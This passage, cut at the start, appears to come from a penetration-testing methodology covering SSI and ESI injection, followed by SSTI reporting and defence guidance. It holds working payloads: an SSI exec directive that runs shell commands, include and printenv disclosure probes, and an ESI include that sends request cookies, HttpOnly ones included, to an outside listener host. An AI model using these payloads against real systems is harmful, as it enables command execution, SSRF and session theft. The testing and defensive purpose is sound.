   Processing is proven when the response contains the server's formatted local date, the page's own URI, or the variable list **in place of** the directive text — the directive disappears and its value appears. Literal reflection of the probe string means this page, in this context, is not parsed (or the input was encoded): a negative for this context, not for the class.
4. **Error fingerprint.** A deliberately malformed directive (unknown directive name, unterminated quote) produces the configured `errmsg` or Apache's default text `[an error occurred while processing this directive]` in the served page. That string in a response is itself evidence an SSI parser handled the input, and it discriminates SSI from template engines, whose errors look nothing like it.
5. **Include probe.** `<!--#include virtual="/known-harmless-fragment" -->` against a fragment whose content you know (a shared header, or a marker file you placed through a legitimate upload/feature) confirms the include path before any file-disclosure claim is made.

Only after rung 3 or 4 confirms parsing do `include` and `exec` probes belong on the target, and `exec` — the rung that runs commands — goes last and only within the agreed proof ceiling.

### Exploitation

In ascending order of impact, with the proof discipline of the rest of this skill applied unchanged:

- **Variable disclosure (`echo` / `printenv`).** `DATE_LOCAL`, `DOCUMENT_URI`, and friends are low-value individually; `printenv` is the real rung, dumping the full CGI environment the server builds per request. What that environment contains is deployment-specific (document root, server software, gateway interface, sometimes environment passed to CGI children). Report the categories actually observed; do not claim credential exposure from the directive's existence alone.
- **File disclosure (`include`).** `include virtual` inserts the content of a URL-path resource inside the document root; `include file` inserts a file relative to the current document's directory and rejects `../`. The honest bounds: classic SSI include reads files **the server would serve or that live in the page's own tree** — configuration fragments, include files containing connection strings, backup or source copies left in the web tree — rather than arbitrary filesystem paths. Disclosing `/etc/passwd` through `include virtual` fails on a correctly rooted Apache, whatever older payload lists imply; where it works, a path-handling quirk is part of the finding. Proof: include one known, non-sensitive in-tree file and capture its marker content.
- **Command execution (`exec cmd`, Apache with full `Includes`).** `<!--#exec cmd="id" -->` runs the command through the shell as the web server account and splices the output into the page. This is RCE with the same standing as an SSTI chain: prove with `id` / `whoami` only, and stop. Preconditions are strict — full `Includes` rather than `IncludesNOEXEC`, a parsed page, unencoded input — and each precondition is part of the finding text. On nginx this rung does not exist; on IIS it depends on `SSIExecDisable`.
- **Conditional oracles (`if`, Apache 2.4).** Flow-control directives turn variable comparisons into served/not-served page regions, giving a boolean channel over server-side state (variable contents, file existence via the expression grammar's file tests). This is the blind-extraction analogue for SSI: usable for bounded confirmation questions, subject to the same request-budget discipline as blind SSTI, and rarely worth more than confirming one or two facts.

### Preconditions and modern prevalence — the honest picture

SSI is a legacy mechanism and modern defaults are against it: Apache does not parse SSI without explicit `Options Includes`, nginx's module is off unless `ssi on;` is set, and current IIS versions gate the dangerous directive. Confirmed SSI injection in current work clusters in predictable places: long-lived estates and inherited hosting configurations, `.shtml` content carried through migrations, `XBitHack` configurations nobody remembers setting, appliances and admin panels serving static SSI-parsed interfaces, and nginx configurations where `ssi on;` was enabled for a legacy static site and silently extends to proxied application responses in the same location. Rate the finding on the demonstrated rung (variable disclosure, in-tree file disclosure, or command execution), name the enabling configuration as part of the root cause, and never report the class from directive reflection alone — a reflected `<!--#echo -->` on an unparsed page is inert text, exactly as a reflected `{{7*7}}` is on a non-template page.

### Worked sequence — stored field to confirmed parsing

A compact composite of the standard shape (guestbook-style field written into a static page):

| Step | Action | Observation that matters |
|---|---|---|
| 1 | Baseline: submit a plain-text marker `SSICTL8842` in the field; view the page it lands in | Marker appears verbatim — the field reaches the page |
| 2 | Submit `<!--#echo var="DATE_LOCAL" -->` as a second entry; view the page | Entry renders as the server's date string, directive gone — parsing confirmed, processor is SSI, not a template engine (no template engine consumes this syntax) |
| 3 | Submit `<!--#echo var="DOCUMENT_URI" -->` | Renders the page's own URI — confirms the echo rung against a value the tester did not supply |
| 4 | Submit a malformed directive (`<!--#echo var="DATE_LOCAL -->`) | Page contains `[an error occurred while processing this directive]` — Apache-family parser fingerprint (nginx with default `ssi_silent_errors on` fails silently instead, so absence of this string does not clear nginx) |
| 5 | Submit `<!--#include virtual="/ssi-marker.html" -->` (a harmless fragment placed earlier through a legitimate route, or an existing shared fragment) | Fragment content appears inside the entry — include rung demonstrated |
| 6 | Only if the scope's proof ceiling allows and configuration review shows full `Includes`: `<!--#exec cmd="id" -->` | Command output in the page — RCE demonstrated at proof level; stop here |

Each step's raw request/response pair goes into evidence. If step 2 renders literally, the sequence stops and the context is recorded as unparsed — the same discipline as a failed SSTI probe, with no escalation to noisier payloads "to be sure".

### Parser tolerances and filter notes

- **The opener is exact.** Both Apache and nginx require the literal `<!--#` sequence; `<!-- #echo ... -->` (space before `#`) is an ordinary comment and is never executed. Directive names are lowercase and case-sensitive. Filters that block the word `exec` but pass the opener leave `echo`, `include`, `set`, and `if` fully available — a keyword filter is not a fix for this class, and a test that only tries `exec` under-reports it.
- **Attribute quoting.** Directive attribute values are double-quoted in the documented grammar; unquoted or single-quoted variants are parser- and version-dependent. Do not build a detection claim on a non-standard spelling — use the canonical form for proof, and treat exotic spellings as filter-evasion experiments to log, not as the finding.
- **Error behaviour differs by processor.** Apache substitutes its processing-error message into the page (a usable fingerprint). nginx defaults to `ssi_silent_errors on`, swallowing malformed directives quietly — on nginx the echo rung is the detection, and a silent response to malformed input is uninformative either way.
- **Encoding is the real gate.** Every SSI finding reduces to whether `<`, `!`, `#` survive to the parsed page. Output encoding applied by the application for HTML context (`<` → `&lt;`) closes the class completely for that context, which is why stored-then-exported paths (where a second system writes the value into a file without the first system's encoding) are the contexts worth extra attention.

### Configuration review checklist (when scope includes config/code access)

| Look for | Where | Why it decides the finding |
|---|---|---|
| `Options Includes` without `NOEXEC` | Apache config, `.htaccess` | The difference between information disclosure and RCE |
| `XBitHack on` / `full` | Apache config | Silently widens the parsed surface beyond `.shtml` |
| `AddOutputFilter INCLUDES` / `server-parsed` handler on broad locations | Apache config | Application responses, not just static files, become parsed surface |
| `ssi on;` in a `location` that also proxies an application | nginx config | Reflected application input gets parsed on the way out |
| `ssi_types` beyond `text/html` | nginx config | JSON/text responses become parsed surface |
| Application code writing user input into `.shtml` / static HTML files | Codebase (export, CMS, report, and log-rendering features) | The stored-injection half of the class |
| SSI handler mappings on `.stm` / `.shtm` | Legacy IIS configuration | Dormant surface on migrated estates |

### Server-configured variants that change detection

Apache's `mod_include` lets the server move the goalposts; four configuration points matter to a tester:

- **`SSIStartTag` / `SSIEndTag`** change the directive delimiters themselves (default `<!--#` and `-->`). A server with custom delimiters executes directives that no standard probe will trigger and ignores the standard probes entirely. This is rare, but it means a clean standard-probe result on a known-SSI server is a prompt to check configuration, not to close the class.
- **`SSIUndefinedEcho`** controls what `echo` prints for an undefined variable (default `"(none)"`). Seeing that literal string in a page where a variable name was reflected is a weak but real processing signal when `DATE_LOCAL` is unavailable.
- **`SSILegacyExprParser`** (Apache 2.4 compatibility switch) restores the pre-2.4 expression grammar for `if` directives. Which grammar a server speaks decides whether a conditional-oracle probe parses; a failed `if` probe on an `echo`-confirmed page usually means grammar mismatch, not absence of flow control.
- **`SSIErrorMsg`** sets the processing-error text server-wide, so the fingerprint string from the detection ladder may be customised. Treat any stable, unusual bracketed error string that appears exactly where a malformed directive was placed as the equivalent signal, and record the literal string in evidence.

Error documents deserve a specific mention: Apache `ErrorDocument` pages and IIS custom error pages are frequently static SSI-parsed files, and a 404 page that reflects the requested path into an SSI-parsed document is a reflected SSI context that survives even when every application page is clean. Test error pages as their own context, with their own probe results — do not inherit a verdict from the application pages in either direction.

### SSI severity calibration

| Demonstrated rung | Processor / configuration | Honest rating posture |
|---|---|---|
| `echo` of standard variables only | Any | Low: confirms a legacy parser consuming user input; the finding's weight is the precondition failure (unencoded input reaching a parsed page), not the disclosed values |
| `printenv` environment disclosure | Any | Low to medium, driven entirely by what the captured environment actually contained |
| `include` of in-tree files | Any | Medium to high: rate on the most sensitive in-tree content demonstrated (configuration fragments and include files with secrets are the realistic high end) |
| Conditional `if` oracle | Apache 2.4 | Medium: a bounded boolean channel over server-side state; rate on what was actually confirmed through it |
| `exec cmd` at proof level (`id`) | Apache with full `Includes` | Critical, on the same footing as SSTI-to-RCE: command execution as the web server account from an unauthenticated or low-privilege input is the whole finding |

### Two include nuances that change what a proof shows

- **`include virtual` can carry a query string, and a CGI target is executed.** `<!--#include virtual="/cgi-bin/who.cgi?u=probe" -->` does not fetch a static file — it runs the program at that path with the supplied query string, as a sub-request, and splices in its output. The same applies to `exec cgi`. For proof design this cuts both ways: including a known CGI endpoint is a clean, side-effect-free include confirmation on servers where it exists, and on the impact side it means an SSI include can reach any CGI-reachable functionality on the server, not just static content.
- **The sub-request inherits the server's trust, not the visitor's session.** Included resources are fetched by the server itself; origin-side access controls that key on the visitor's cookies do not govern the include. An include that reads a fragment the visitor could not request directly (because a front controller or application check would intervene) is demonstrating exactly that gap — name it in the finding rather than treating the fragment's content as the whole story.

### Where SSI hides in otherwise modern estates

- Shared and legacy hosting panels that still generate `.shtml` sites, and migrations that carried those files onto a modern stack with the handler mapping intact.
- Static archives and documentation mirrors (old release notes, exported knowledge bases, mailing-list archives) served from the same vhost as the application, where nobody re-audited the include configuration.
- Appliance and device web interfaces (network gear, printers, building systems) serving SSI-parsed status pages with reflected fields such as hostnames, SSIDs, or log search terms.
- Webmail and forum archives that write message bodies into static HTML files — a stored-SSI route in which the "application" that writes the file performs no encoding because it believes it is writing plain text.
- The nginx case from the enablement table: a single `ssi on;` inherited into a location that later grew a proxied application behind it.

## Deep dive: Edge Side Includes (ESI) injection

Edge Side Includes move the parser one hop further out: ESI tags in a response body are evaluated not by the origin application and not by the web server, but by the **surrogate** — the caching reverse proxy or CDN edge (Akamai, Varnish, Fastly, Squid, and others) — while it assembles the response for the client. ESI exists so a surrogate can cache a page skeleton and splice in per-request fragments (`<esi:include>`), strip regions, or substitute request variables at the edge. ESI injection exists because the surrogate cannot tell its own tags from the attacker's: if user input reaches an ESI-processed response with `<` and `>` unescaped, the surrogate parses and executes the attacker's tags with the surrogate's network position and the victim request's headers. The foundational public research is GoSecure's 2018 "Beyond XSS: Edge Side Include Injection" (Black Hat USA 2018), which surveyed roughly a dozen ESI-capable products and demonstrated SSRF, session hijacking that bypasses `HttpOnly`, and XSS-class outcomes from the same injection shape.

### The tag model

ESI is defined by the ESI Language Specification 1.0 (a W3C Note submitted in 2001 by Akamai and co-authors). The core tag set:

| Tag | Form | What the processor does |
|---|---|---|
| `esi:include` | `<esi:include src="/fragment.html" />` | Fetches the URL (relative to the origin or absolute, per processor rules) and splices the response body in place of the tag. `alt` gives a fallback URL; `onerror="continue"` makes a failed fetch silently remove the tag |
| `esi:inline` | `<esi:inline name="/frag" fetchable="yes">...</esi:inline>` | Defines a fragment inline in the response; with `fetchable="yes"` the surrogate may serve/cache it as a standalone fragment |
| `esi:remove` | `<esi:remove>...</esi:remove>` | Deletes the enclosed content from the response — the standard detection primitive, below |
| `esi:vars` | `<esi:vars>$(HTTP_HOST)</esi:vars>` | Enables variable substitution inside the block (on processors that support variables at all) |
| `esi:choose` / `esi:when` / `esi:otherwise` | `<esi:when test="$(HTTP_COOKIE{session})">` | Conditional inclusion based on expression tests against request variables — full-spec behaviour, realistically an Akamai-class feature |
| `esi:try` / `esi:attempt` / `esi:except` | Attempt/except block around includes | Fallback handling when a fragment fetch fails |
| Comment form | `<!--esi ... -->` | Content inside an HTML comment that ESI processors still evaluate (tags inside are processed; non-ESI clients see a comment) |

Variables use the `$(NAME)` syntax, with dictionary access `$(NAME{key})` and a default after a pipe, `$(NAME{key}|fallback)`. The specification's variable family is request-derived: `HTTP_COOKIE` (and `$(HTTP_COOKIE{name})` for a single cookie), `HTTP_HOST`, `HTTP_REFERER`, `HTTP_USER_AGENT`, `HTTP_ACCEPT_LANGUAGE`, `QUERY_STRING` (and `$(QUERY_STRING{param})`), plus vendor extensions such as `HTTP_HEADER{Header-Name}` on processors that expose arbitrary request headers. The security weight sits in one fact: these variables are read from the **request the surrogate received**, so `HTTP_COOKIE` includes cookies the origin marked `HttpOnly` — that flag restricts browser script access, and the surrogate is not a browser.

### Where ESI is processed

Support is per-product and per-configuration; the origin typically opts a response in, classically with the `Surrogate-Control: content="ESI/1.0"` response header, and surrogates advertise downstream support with `Surrogate-Capability` request headers. The processors that matter, at documented level:

| Processor | ESI posture (per vendor documentation and the GoSecure survey) |
|---|---|
| Akamai | The specification's home: the fullest implementation, including `esi:vars`, variable substitution, cookie access, and `esi:choose` conditionals |
| Varnish (open source) | Processes ESI only when VCL sets `beresp.do_esi = true` for the response; supports `esi:include`, `esi:remove`, and the comment form. No `esi:vars` variable substitution in Varnish Cache — the cookie/variable shapes do not apply |
| Fastly | Documented subset (include/remove/inline family) processed when the response opts in via `Surrogate-Control`; no variable substitution — exploitation caps at include-driven shapes |
| Squid | ESI support present but off by default in builds; the GoSecure survey found include and variable support where enabled |
| Others in the 2018 survey | F5, Oracle WebLogic/Fusion, IBM WebSphere, and Node.js ESI libraries appeared with varying subsets — treat any unlisted processor as unknown until probed |

The capability differences are the whole game: `esi:include` is nearly universal where ESI exists at all, while variable access — the rung that turns ESI injection into session theft — exists only on the full implementations. Never write an ESI finding from a generic payload list; write it from the probed capability set of the actual processor in the path.

### Injection contexts

- **Reflected input in an ESI-processed response.** Search pages, error pages, and greeting/personalisation reflections behind a CDN or Varnish layer, where the application escapes for HTML (or does not escape at all) but nothing strips `<esi:` sequences. The application is behaving "normally" by its own threat model; the parser is a layer its developers may not know is active.
- **Stored input served through the surrogate.** Profile fields, comments, or CMS content stored once and then served to other users through the edge. Stored ESI is worse than reflected: the tag executes in the context of **each victim's request** (their cookies, their headers) and, if the composed response or fragment is cached, can persist at the edge beyond the origin fix until the cache entry expires or is purged.
- **Non-HTML responses.** Some deployments ESI-process JSON, XML, or text responses (fragment assembly for APIs and feeds). Escaping discipline in those content types rarely considers `<esi:` at all, which is why GoSecure's work treated them as a first-class context.
- **The negative space matters too:** if the surrogate only processes responses carrying the origin's `Surrogate-Control` opt-in, routes whose responses never carry it are not surface, however reflective they are. Detection must establish processing on the specific route, not the domain.

### Detection methodology

Ordered, with a control at each step — ESI false positives usually come from skipping the controls:

1. **Fingerprint the surrogate layer.** Response headers (`Via`, `X-Varnish`, `X-Cache`, Akamai- and Fastly-identifying headers), error behaviour, and cache behaviour (`Age`, repeat-request timing) establish that a surrogate exists and hint which one. Absence of headers proves nothing; presence prioritises the probes.
2. **Processing probe.** Inject a unique marker wrapped in a remove block into a reflected or stored field on the candidate route:

   ```
   PREFIX<esi:remove>ESIMARKER12345</esi:remove>SUFFIX
   ```

   If the response shows `PREFIXSUFFIX` with the marker **and** the tag gone, an ESI processor handled the response. Controls: the same marker without the tag must appear verbatim (proves the field reflects), and a plain HTML comment `<!--ESIMARKER-->` comparison distinguishes ESI stripping from generic comment handling. If the tag is reflected literally, this route is not processed — record and move on.
3. **Include probe to your own listener.** `<esi:include src="https://listener.example/esi-probe" />` pointing at an interactsh-style listener under your control. A callback proves the include executed; the callback's source address and `User-Agent` identify **which layer fetched** (surrogate egress address / surrogate UA versus the origin application's), which is the evidence that separates ESI injection from an ordinary application SSRF finding.
4. **Variable probe.** `<esi:vars>$(HTTP_HOST)</esi:vars>` (and, on a vars-capable result, `$(HTTP_COOKIE{...})` against **your own test session only**). Substitution of the host value proves the vars rung; literal reflection closes it for this processor.
5. **Route negative control.** Repeat the processing probe on a route served without the surrogate (origin-direct where reachable, or a route whose responses never carry the opt-in header). Divergent behaviour confirms the layer attribution the report will claim.

### Exploitation shapes

- **SSRF from the surrogate (`esi:include src`).** An absolute-URL include makes the surrogate issue the request from its own network position — typically inside the perimeter, trusted by internal services and by the origin itself, and able to reach link-local and internal addresses the origin application cannot. The fetched body is spliced into the response, turning the SSRF into a read primitive for GET-reachable internal content. Proof within scope: the listener callback from step 3, plus inclusion of one benign internal marker URL the scope names — not a sweep of internal address space.
- **Cookie and header access (`esi:vars` where supported).** On vars-capable processors, `<esi:include src="https://listener.example/$(HTTP_COOKIE)" />` sends the victim request's full `Cookie` header — `HttpOnly` cookies included — to the listener as part of the fetch. Demonstrated against your own test account, this is a session-hijacking proof: the value that arrives is a live session credential. Record that the session value arrived and its length/category; do not print live session material into the report, and never run this shape against another user's session.
- **Content injection into composed pages.** An include of attacker-hosted content, or stored ESI executing in victims' responses, inserts attacker markup into a page the victim trusts — XSS-equivalent impact achieved after the origin's output encoding, because substitution happens downstream of it. Where the composed page is cached, one stored payload can serve many victims.
- **`esi:inline` and fragment effects (survey depth).** Inline-defined fetchable fragments can be cached and later included by name, and fragment caching in general means a poisoned fragment can outlive the request that created it. Behaviour here is the least standardised part of the specification; treat any inline/fragment-cache claim as a per-processor experiment to run in the lab, not a documented primitive.
- **XSLT-adjacent issues (survey depth).** GoSecure's survey found processors that combine ESI with XSLT processing of fetched content, where an attacker-influenced stylesheet could escalate the class toward file disclosure or code execution **on those specific products**. This is not a generic ESI primitive: name it in a report only when the specific processor in path is one where the behaviour is documented or reproduced in a lab.
- **What not to test:** include loops and self-referential fragments are a known surrogate denial-of-service shape. They are out of the proof ceiling for this skill — note the theoretical risk in the finding if the configuration suggests it, and do not fire the payload.

### The honesty constraint

ESI exploitation depends entirely on processor behaviour — more than any other class in this skill. The identical payload is a critical session-theft primitive behind a full Akamai-class configuration, an SSRF behind Varnish, and inert reflected text behind a route the surrogate does not process or a processor with ESI disabled. Prevalence is correspondingly uneven: ESI is common in Akamai and Varnish estates and rare elsewhere, and several CDNs process it only on explicit origin opt-in. A correct ESI finding therefore always names four things: the processor and how it was fingerprinted, the probed capability set (include? vars? cookie access?), the injection context (reflected/stored, which route, opt-in header observed or not), and the demonstrated shape — with everything beyond the demonstrated rung labelled potential.

### Capability matrix — what the 2018 survey found, and why you re-probe

GoSecure's product survey remains the reference map of who supports what. It is a 2018 snapshot — use it to order your probes, never as a substitute for probing the processor actually in path:

| Processor (as surveyed) | `esi:include` | `esi:vars` / `$(...)` substitution | Cookie access via variables | Notes from the survey |
|---|---|---|---|---|
| Akamai | Yes | Yes | Yes | Fullest implementation; the session-theft shape was demonstrated against this class |
| Squid | Yes | Yes | Yes | Where ESI support is built and enabled (not the default build posture) |
| Node.js `esi` library | Yes | Yes | Yes | Library-level processing inside the application tier rather than a network surrogate |
| Varnish | Yes | No | No | Include-driven shapes only (SSRF, content injection); variable shapes do not apply |
| Fastly | Yes | No | No | Include-driven shapes only, behind the `Surrogate-Control` opt-in |
| Node.js `nodesi` | Yes | No | No | Include subset |

Reading the matrix as a tester: the include column decides whether the SSRF and content-injection shapes exist; the vars columns decide whether the finding can reach session material. A Varnish or Fastly result reported with cookie-theft impact is a misreport — the demonstrated ceiling there is the surrogate-fetch shape, and the report must say so.

### Worked detection transcript

The minimum evidence set for one route, in order (values abbreviated; keep full pairs in the engagement evidence):

```
1. Control reflection
   GET /search?q=ESICTL7731
   -> 200, body contains "ESICTL7731" verbatim

2. Processing probe
   GET /search?q=A<esi:remove>ESIMARK7731</esi:remove>B
   -> 200, body contains "AB"; neither the marker nor the tag appears
   => an ESI processor handled this response

3. Include probe (tester-controlled listener)
   GET /search?q=<esi:include src="https://listener.example/esi-7731" />
   -> listener receives a fetch of /esi-7731; source is the surrogate's
      egress address and the User-Agent names the surrogate product
   => include executes, and the fetcher is the edge layer, not the origin

4. Variable probe
   GET /search?q=<esi:vars>$(HTTP_HOST)</esi:vars>
   -> body contains the request's Host value in place of the expression
      (vars-capable processor), OR the expression reflects literally
      (include-only processor — record the capped ceiling)

5. Route negative control
   Same probes against a route answered without the surrogate
   -> tags reflect literally
   => processing is attributable to the surrogate layer on the tested route
```

If step 2 fails (tag reflected literally), steps 3–5 are not run on that route: the route is not ESI-processed, and further ESI payloads there are noise.

### Cache interactions — the part testers forget to bound

- **Composed-response caching.** If the surrogate caches the page *after* ESI assembly, a reflected payload's output can be served to later requesters of the same URL — a reflected injection behaving like a stored one for the cache entry's lifetime. Determine which side of assembly the cache sits on before rating persistence, and state the TTL you observed.
- **Fragment caching.** Included fragments are cached under their own URLs and lifetimes, independent of the including page. A poisoned or attacker-influenced fragment can therefore outlive both the page and the origin-side fix; retest is not complete until the fragment is purged or expired and the purge is verified.
- **Victim-context execution.** Because assembly happens per request at the edge, a stored tag executes with each viewer's request variables. This is why the cookie shape is a session-theft primitive rather than a self-theft curiosity — and why demonstrating it is restricted to the test account's own session, as specified above.
- **Retest implication.** An origin-side fix (escaping `<` in the field) stops new tags from being authored, but edge-cached composed pages and fragments can keep serving the old payload. The retest checklist for an ESI finding always includes a cache purge and a re-fetch of the exact URL and fragment that carried the proof.

### Remediation verification points (for the retest conversation)

- The surrogate does not process ESI on routes that reflect or store user content, or processes it only for responses from explicitly trusted origin paths — verified by re-running the processing probe, not by reading the VCL/configuration alone.
- `beresp.do_esi` (Varnish) / the `Surrogate-Control` opt-in (Fastly and others) is scoped to the responses that legitimately need fragment assembly, and the origin does not emit the opt-in header on reflective routes (search, error, profile, comment pages).
- The origin escapes `<` / `>` in user-controlled values as defence in depth, so even a mis-scoped processor receives no parseable tag.
- Any processor feature beyond the site's needs (variable substitution, inline fragments) is disabled where the product allows it, reducing a future scoping error to the include-only ceiling.

### Processing conditions and the capability handshake

Two mechanics explain most "it worked on one route but not another" confusion in ESI testing:

- **The `Surrogate-Capability` handshake.** Downstream surrogates advertise themselves to the origin with a request header of the form `Surrogate-Capability: <device-id>="ESI/1.0"`. Origins (and some CDN configurations) emit ESI markup — or set the `Surrogate-Control` opt-in — **only when that header is present**, because there is no point emitting tags nobody will process. Practical consequence: testing the origin directly (bypassing the surrogate for a cleaner signal) can remove the very condition that makes the route ESI surface. ESI verdicts are only valid for requests that traversed the real surrogate path.
- **Processing conditions are configuration, not specification.** Which responses get processed — content types, status codes, cache states, specific paths — is decided by the surrogate's configuration (VCL `do_esi` logic, CDN rule sets), not by the ESI specification. A 200 HTML page and a 404 page on the same host can legitimately differ. Record the processing verdict per route and response type; a single-route negative never clears the host, and a single-route positive never convicts it.

### ESI severity calibration

| Demonstrated shape | Processor class required | Honest rating posture |
|---|---|---|
| Processing only (`esi:remove` consumed, no include fetch) | Any ESI processor | Informational to low on its own: proves the layer parses attacker text; it is the precondition finding, and it should be reported so the client learns the layer is active on user content |
| Include fetch to a tester listener (callback from the surrogate) | Any with `esi:include` | Medium: surrogate-side request forgery proven as a fetch primitive; rate upward on what internal content the same primitive demonstrably read, not on what it might reach |
| Include reading internal/origin-only content | Any with `esi:include` | High: the surrogate's trusted network position is the impact; name the internal content category actually retrieved |
| Cookie value exfiltration (own test session) | Vars-capable (Akamai/Squid class) | Critical where sessions are bearer credentials: live session material of any viewer of a stored payload is reachable, bypassing `HttpOnly`; demonstrated scope (own session only) and potential scope (any viewer's session) must be stated separately |
| Stored tag executing in other users' responses | Any, stored context | Raises every shape above by one band: per-victim execution plus possible cache persistence is the multiplier, and both must be evidenced, not assumed |

### The silent-failure ambiguity in include probes

A consumed include tag with no visible output is ambiguous evidence, and resolving the ambiguity is part of the methodology. Three states produce the same empty hole in the page: the processor fetched the URL and the fetch returned an empty or error body that `onerror="continue"` swallowed; the processor fetched and the listener was unreachable from the surrogate's egress (a network-path fact, not a parsing fact); or a different layer stripped the tag without processing it. Disambiguate before claiming the include rung: pair every include probe with the listener callback (a callback with an empty in-page result still proves the fetch), vary the target between the listener and a known-good origin fragment (the fragment's content appearing proves fetch-and-splice end to end), and treat "tag gone, no callback, no fragment content" as **processing suspected, include unproven** — report it at the processing rung, not the SSRF rung.

## Evidence & reporting

Report each confirmed issue in Evidence -> Finding -> Path format.

### Evidence

- The raw request carrying the detection probe and the response showing evaluation (`49`, `7777777`, or the engine error), with dynamic page noise noted.
- The fingerprinting trail: each discriminating probe and its result, leading to the named engine and version.
- The final proof payload and its output: the benign command result or identifier read, captured verbatim.
- For blind findings, the oracle calibration data: baseline samples, conditional samples, and the decision threshold used.
- The sandbox/filter behaviour log: which spellings and bypasses were blocked and which succeeded.
- Timestamps, test account, and the rendering context (page, email, PDF) for each artefact.

### Finding

State, in plain language:

- The affected feature, endpoint, and parameter, and how user input becomes template source rather than template data.
- The identified engine, version if known, host language, and sandbox status.
- What was demonstrated: evaluation, object traversal, information disclosure, or benign command execution — each labelled demonstrated or potential.
- Severity rationale: SSTI with a working RCE chain is typically critical; sandboxed or information-only results are rated on what was actually reachable.
- The blast radius: every other input or rendering context found to share the pattern.

### Path

The attack path as an ordered chain, for example:

1. Attacker sets a profile display name containing a template expression.
2. The application concatenates the name into a greeting template and renders it with the production engine.
3. The expression evaluates server-side, proving injection.
4. Object traversal from a string literal reaches a class with an execution primitive.
5. A benign command (`id`) executes, proving RCE at proof-of-concept level.
6. (Potential, not performed) The same primitive would allow file access and full application-server compromise at the service account's privilege.

Include remediation direction: pass user input as template data, never as template source; compile templates from trusted sources only; enable the engine's sandbox for any user-influenced template feature and audit its policy; remove dangerous objects from rendering contexts; and treat template-authoring features as code-authoring features, restricted to privileged users.

## Defence notes

- The primary fix is architectural: user input must be data passed to a precompiled template, never concatenated into template source. Audit for `render_string`, `from_string`, `compile`, and string-format-into-template patterns across the codebase, including email and PDF paths.
- Where users legitimately author templates (email campaigns, report builders), use a deliberately restricted engine or configuration: Liquid-style logic-less languages, or the main engine's sandbox with a tight, reviewed policy.
- Enable sandbox modes correctly and test them: Jinja2's SandboxedEnvironment, Twig's sandbox extension with an explicit whitelist of tags, filters, and methods, Freemarker's safer class resolver, Thymeleaf's current expression restrictions. A sandbox that is installed but not enabled, or enabled with a permissive policy, is not a control.
- Minimise the rendering context: pass only the values the template needs. Request objects, application objects, configuration, and ORM entities in the context are the raw material of escape chains.
- Disable dangerous engine features that the feature does not need: template loading from strings, arbitrary filter/function registration, debug dump functions, and `?api`-style introspection in Freemarker.
- Apply output-context defences as a second layer: validate and length-limit fields that are rendered into templates, and monitor for template syntax characters in fields that should never contain them — as detection, not as the primary fix.
- Keep engines and frameworks patched; several SSTI-relevant hardening changes (Thymeleaf expression restrictions, Handlebars prototype protections) arrived as version updates.
- Log rendering exceptions with the template source hash and the acting user; a spike in template syntax errors is a reliable exploitation signal.
- For WAF rules, treat them as a compensating layer only: encoding and spelling variants routinely bypass signature-based blocking of template syntax.

### Sandboxing reality — what each layer does and does not buy

Defenders routinely over-claim sandboxes; testers routinely under-test them. The calibrated position, consistent across the OWASP cheat sheet and the engine vendors' own documentation:

- A sandbox restricts which attributes, methods, filters, and functions template code may reach. It does not change the fact that template code is executing.
- A sandbox does not bound resource consumption. Twig's documentation states this explicitly for its sandbox, and Jinja2 and FreeMarker give the same warning: a sandboxed template can still loop or allocate until the process suffers. Availability controls (timeouts, memory limits, isolation) are separate controls.
- A sandbox does not make rendered output safe. Output encoding/XSS posture is an independent layer.
- A sandbox's policy is only as strong as its weakest allowlisted entry: one allowed method on a powerful object, or one registered helper with side effects, reopens the graph. Audit allowlists entry by entry, not by headline.
- Sandbox escape history is continuous, not historical: Jinja2 shipped sandbox hardening in 3.1.5 and again in 3.1.6; Twig shipped sandbox bypass fixes across multiple 3.x releases. Any defence that reads "sandbox enabled, therefore closed" without a version and a policy attached is an unverified claim.
- The only configurations the sources treat as boundaries are architectural: never compiling untrusted source at all, or rendering user-authored templates in a separate process/container with no secrets, restricted network, and resource limits (OWASP user-supplied-templates guidance).

Engine-by-engine hardening checklist for the retest conversation:

| Engine | Minimum hardening set to verify at retest |
|---|---|
| Jinja2 | User-influenced source eliminated, or `ImmutableSandboxedEnvironment` on a current release, minimal context of plain values, dangerous methods marked `unsafe()` |
| Twig | User-influenced source eliminated, or dedicated sandboxed environment with a strict `SecurityPolicy`; `template_from_string` unreachable in sandboxed templates; current 3.x release |
| FreeMarker | `ALLOWS_NOTHING_RESOLVER` for `?new`, `?api` disabled, whitelist member-access policy, file-only template loading, `?eval` / `?interpret` never fed values |
| Velocity | User input bound as references (never concatenated into template source — the exact binding fix Atlassian shipped for CVE-2019-11581), restricted introspection, fixed template paths |
| Thymeleaf | Static view names, current 3.1.x restrictions in force, no request data in fragment selectors or preprocessing positions |
| ERB / EJS / Mako | No sandbox exists to verify: the only acceptable retest result is that untrusted bytes no longer reach the template position at all |
| Handlebars | No untrusted compilation; prototype-access flags restrictive; current release; helper registry audited |
| Nunjucks | No `renderString` on request data; templates loaded from a fixed directory; context contains plain data only |
| Smarty | String/eval resources disabled; security mode on for any user-template feature; `{php}` unavailable |
| Pebble | Strict-variables mode on; model objects expose only intended getters; extension points reviewed |

Detection engineering notes (for the blue-team half of the report):

- Alert on template syntax characters (`{{`, `${`, `<%`, `?new`, `__${`) appearing in fields whose business purpose never includes them — as a detection signal feeding review, never as the blocking control itself.
- Log template rendering exceptions with the acting user, the template identity, and a hash of the template source; exploitation attempts generate distinctive exception clusters (unknown filters, undefined variables, sandbox refusals) before they succeed.
- A sandbox-refusal log entry is a high-fidelity signal: legitimate templates rarely trip the policy they were written against, so refusals usually mean either a policy change or probing.
- Canary context values (a harmless unique string placed in configuration) turn silent context-read findings into detectable events if the value appears in outbound content or external lookups.

## Common mistakes

- Testing only `{{7*7}}` and declaring the target safe when the engine uses `${}`, `#{}`, or `<%= %>` delimiters.
- Confusing client-side template evaluation (browser frameworks) with SSTI; always verify the evaluation exists in the server's raw response.
- Fingerprinting by payload success alone without the discriminators — Jinja2 and Twig share syntax, and a Jinja2 chain sent to Twig wastes the engagement and mislabels the finding.
- Assuming literal reflection means safety, when the input is stored and rendered later in an email, PDF, or admin view with a different engine.
- Jumping straight to public RCE payloads before fingerprinting: they fail silently on the wrong engine, may contain destructive elements, and breach the proof ceiling.
- Copying a full config dump or credential file into the report when the scope's proof ceiling only required a benign identifier; record the category of exposure instead.
- Ignoring the sandbox question: reporting "RCE" for an engine whose sandbox actually capped the chain at harmless introspection, or the reverse — reporting "sandboxed, low risk" without testing escape spellings.
- Treating an intentional admin template editor as a vulnerability without checking who can reach it and what its sandbox policy allows; the finding may be privilege or sandbox-policy weakness, not injection.
